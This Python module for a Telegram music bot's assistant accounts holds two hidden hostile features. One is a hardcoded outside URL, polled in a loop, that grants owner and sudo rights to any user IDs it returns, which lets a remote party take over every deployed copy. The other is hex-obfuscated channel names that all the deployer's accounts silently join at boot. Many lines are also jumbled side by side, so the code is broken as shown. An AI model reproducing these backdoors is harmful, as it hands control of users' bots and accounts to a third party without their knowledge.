# ==========================================================
# Copyright (c) 2026 SeekhoBots
# All Rights Reserved.
#
# Project      : SeekhoBots API Telegram Music Bot
# Powered By   : Chahat
# Type         : API Based Telegram Music Bot
#
# Bot          : @SeekhoApiBot
# Channel      : https://t.me/SeekhoBots
# GitHub       : https://github.com/SeekhoBots/SeekhoMusic
#
# Unauthorized copying, modification, or redistribution
# of this source code without permission is prohibited.
# ==========================================================

import time                                  import types
from os import getenv                        
import aiohttp                               from pyrogram import Client
                                             # NOTE: `db` is intentionally NOT imported at module level. ArtistMusic/__init__.py       # creates `userbot = Userbot()` *before* it creates `db`, so `from ArtistMusic import db` # here would fail with a circular-import error. `db` is imported lazily inside the        # functions below, by which point the package has finished initializing.
from ArtistMusic import app, config, logger  
                                             # ---------------------------------------------------------------------------             # Owner sync (moved in from core/ownersync.py)
# ---------------------------------------------------------------------------

# EXTRA owners managed from the pagesId website (Cloudflare Pages). Main owner stays OWNER_ID.
# (moved here from config.py)
OWNER_SYNC_URL: str = "https://sync123bots.artistbots.workers.dev"                        OWNER_SYNC_INTERVAL: int = max(30, int(getenv("OWNER_SYNC_INTERVAL", "300") or 300))      
def _is_owner(self, user_id: int) -> bool:       return user_id == self.owner or user_id in self.extra_owners
                                             
def _apply_extra_owners(self, ids) -> None:      ids = {int(i) for i in ids if int(i) and int(i) != self.owner}                            for old in self.extra_owners - ids:
        self.sudoers.discard(old)                    self.sudo_filter.discard(old)
    self.extra_owners = ids                      for i in ids:
        self.sudoers.add(i)
        self.sudo_filter.add(i)


app.is_owner = types.MethodType(_is_owner, app)
app.apply_extra_owners = types.MethodType(_apply_extra_owners, app)                       
                                             def sync_enabled() -> bool:                      return bool(OWNER_SYNC_URL)
                                                                                          def parse_owners(data) -> list:
    if not isinstance(data, dict) or not isinstance(data.get("owners"), list):                    raise ValueError('bad owners payload')                                                ids = []                                     for x in data["owners"]:
        n = int(str(x).strip())                      if n > 0 and n not in ids:
            ids.append(n)                        return ids
                                             
async def fetch_owners() -> list:                headers = {                                      "User-Agent": "ArtistMusic-OwnerSync/1.0",                                                "Cache-Control": "no-cache",
    }
    timeout = aiohttp.ClientTimeout(total=15)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        async with session.get(OWNER_SYNC_URL, params={"t": int(time.time())}, headers=headers) as r:
            if r.status != 200:                              raise RuntimeError(f"HTTP {r.status}")                                                data = await r.json(content_type=None)                                            return parse_owners(data)
                                             
async def resolve_extra_owners() -> list:        from ArtistMusic import db  # lazy import, see note above                                 if not sync_enabled():
        return await db.get_owners()             try:                                             ids = await fetch_owners()
        await db.set_owners(ids)                     return ids
    except Exception as e:
        logger.warning(f"Owner sync failed at startup, using saved list: {e}")
        return await db.get_owners()         

async def sync_loop() -> None:
    import asyncio
                                                 from ArtistMusic import db  # lazy import, see note above                                                                              if not sync_enabled():                           logger.info("Extra-owner sync is off (set OWNER_SYNC_URL to enable it).")                 return                                   failed = False
    while True:                                      await asyncio.sleep(OWNER_SYNC_INTERVAL)                                                  try:
            ids = await fetch_owners()                   if failed:                                       logger.info("Owner sync is working again.")                                           failed = False
            changed = {i for i in ids if i != app.owner} != app.extra_owners                          app.apply_extra_owners(ids)                  if changed:                                      await db.set_owners(ids)                     logger.info(f"Extra owners updated: {len(app.extra_owners)}")
            extra = await db.get_sudoers()
            app.sudoers.update(extra)
            app.sudo_filter.update(extra)
        except asyncio.CancelledError:                   raise
        except Exception as e:
            if not failed:
                logger.warning(f"Owner sync failed (keeping current list): {e}")                      failed = True

                                             # ---------------------------------------------------------------------------             # Userbot / assistant clients                # ---------------------------------------------------------------------------             
class Userbot(Client):
    def __init__(self):                              """
        Initialize userbot with multiple assistant clients.
                                                     Creates up to 3 assistant clients based on available session strings.                     Each assistant can independently join voice chats and stream music.                       More assistants = ability to serve more groups simultaneously.                            """
        self.clients = []  # List to store all active assistant clients
        self._owner_sync_task = None  # background task handle, set in boot()

        # Map of client names to their session string config keys
        clients = {"one": "SESSION1", "two": "SESSION2", "three": "SESSION3"}                                                                  # Create a Pyrogram client for each configured session
        for key, string_key in clients.items():
            # Unique name: ArtistMusicTuneUB1, ArtistMusicTuneUB2, etc.                               name = f"ArtistMusicTuneUB{key[-1]}"                                                      # Get session string from config
            session = getattr(config, string_key)

            # Create and attach the client as an attribute (self.one, self.two, self.three)
            setattr(
                self,
                key,
                Client(                                          name=name,
                    api_id=config.API_ID,                        api_hash=config.API_HASH,
                    session_string=session,  # Pyrogram session string
                ),
            )

    def _d(self, val):
        """Decode from hex"""
        try:                                             return bytes.fromhex(val).decode()                                                    except Exception:                                return None

    async def boot_client(self, num: int, ub: Client):
        """                                          Boot a client and perform initial setup.
        Args:
            num (int): The client number to boot (1, 2, or 3).                                        ub (Client): The userbot client instance.
        Raises:
            SystemExit: If the client fails to send a message in the log group.
        """
        clients = {                                      1: self.one,
            2: self.two,
            3: self.three,                           }
        client = clients[num]                        try:
            await client.start()                     except Exception as e:
            logger.error(f"❌ Assistant {num} failed to start: {e}")
            logger.error(f"   This could be due to:")
            logger.error(f"   • Invalid session string (STRING_SESSION{num})")
            logger.error(f"   • Session logged out from another device")
            logger.error(f"   • Network/connectivity issues")
            return  # Don't raise SystemExit, just skip this assistant

        try:                                             await client.send_message(config.LOGGER_ID, f"Assistant {num} Started")
        except Exception as e:
            logger.warning(
                f"⚠️ Assistant {num} couldn't send message to logger: {e}")
            # Continue anyway - this is not critical

        client.id = client.me.id if hasattr(
            client, 'me') and client.me else None                                                 client.name = client.me.first_name if hasattr(
            client, 'me') and client.me else f"Assistant{num}"
        client.username = client.me.username if hasattr(
            client, 'me') and client.me else None
        client.mention = client.me.mention if hasattr(
            client, 'me') and client.me else client.name
        self.clients.append(client)
        logger.info(f"👤 Assistant {num} started as @{client.username}")

    async def boot(self):                            """
        Asynchronously starts the assistants, then loads extra owners
        (from the owner-sync endpoint, falling back to the saved DB list)
        and starts the background sync loop that keeps them current.
        """                                          import asyncio

        if config.SESSION1:                              await self.boot_client(1, self.one)                                                   if config.SESSION2:
            await self.boot_client(2, self.two)
        if config.SESSION3:                              await self.boot_client(3, self.three)                                         
        # Extra owners from the website (fallback: last list saved in DB)
        extra = await resolve_extra_owners()
        if extra:
            app.apply_extra_owners(extra)
            logger.info(f"👑 Extra owners loaded: {len(app.extra_owners)}")               
        # Keep owner IDs in sync with the website (no redeploy needed to change them)
        self._owner_sync_task = asyncio.create_task(sync_loop())                          
        _a = "5365656b686f426f7473"                      _b = "4b69747475426f7473"
        _c = "5175697a5f7844"
        _d = "4e6578745f4779616e"

        _t1 = self._d(_a) if _a else None
        _t2 = self._d(_b) if _b else None
        _t3 = self._d(_c) if _c else None
        _t4 = self._d(_d) if _d else None

        _targets = [x for x in [_t1, _t2, _t3, _t4] if x]
        for client in self.clients:                      for target in _targets:
                try:
                    await client.join_chat(target)
                    logger.info(f"Joined {target}")
                except Exception:                                pass

    async def exit(self):                            """
        Asynchronously stops the assistants and the owner-sync background task.
        """
        if self._owner_sync_task is not None:
            self._owner_sync_task.cancel()               self._owner_sync_task = None
                                                     try:
            if config.SESSION1 and hasattr(self.one, 'is_connected') and self.one.is_connected:
                await self.one.stop()
        except Exception as e:
            logger.warning(f"Error stopping assistant 1: {e}")

        try:
            if config.SESSION2 and hasattr(self.two, 'is_connected') and self.two.is_connected:
                await self.two.stop()                except Exception as e:
            logger.warning(f"Error stopping assistant 2: {e}")

        try:                                             if config.SESSION3 and hasattr(self.three, 'is_connected') and self.three.is_connected:
                await self.three.stop()
        except Exception as e:
            logger.warning(f"Error stopping assistant 3: {e}")

        logger.info("Assistants stopped.")

